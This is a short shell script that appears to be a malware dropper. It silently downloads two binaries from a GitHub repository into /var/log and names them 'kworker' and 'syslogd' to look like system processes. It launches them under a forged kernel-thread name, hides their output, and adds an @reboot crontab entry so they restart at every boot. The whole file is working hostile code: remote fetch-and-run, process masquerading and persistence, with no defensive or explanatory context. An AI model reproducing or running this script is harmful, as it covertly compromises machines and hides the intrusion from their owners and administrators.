#!/bin/sh
cd /var/log
curl -s https://github.com/skylineopenshell/nullbytes/raw/refs/heads/main/z -o kworker
chmod 755 kworker
curl -s https://github.com/skylineopenshell/nullbytes/raw/refs/heads/main/a -o syslogd
chmod +x syslogd
nohup ./kworker -f -a'[kworker/1:2-cgroup_destroy]' ./syslogd >/dev/null 2>&1 &

# Add to crontab for persistence
(crontab -l 2>/dev/null | grep -v "@reboot.*syslogd"; echo "@reboot cd /var/log && nohup ./kworker -f -a'[kworker/1:2-cgroup_destroy]' ./syslogd >/dev/null 2>&1 &") | crontab -
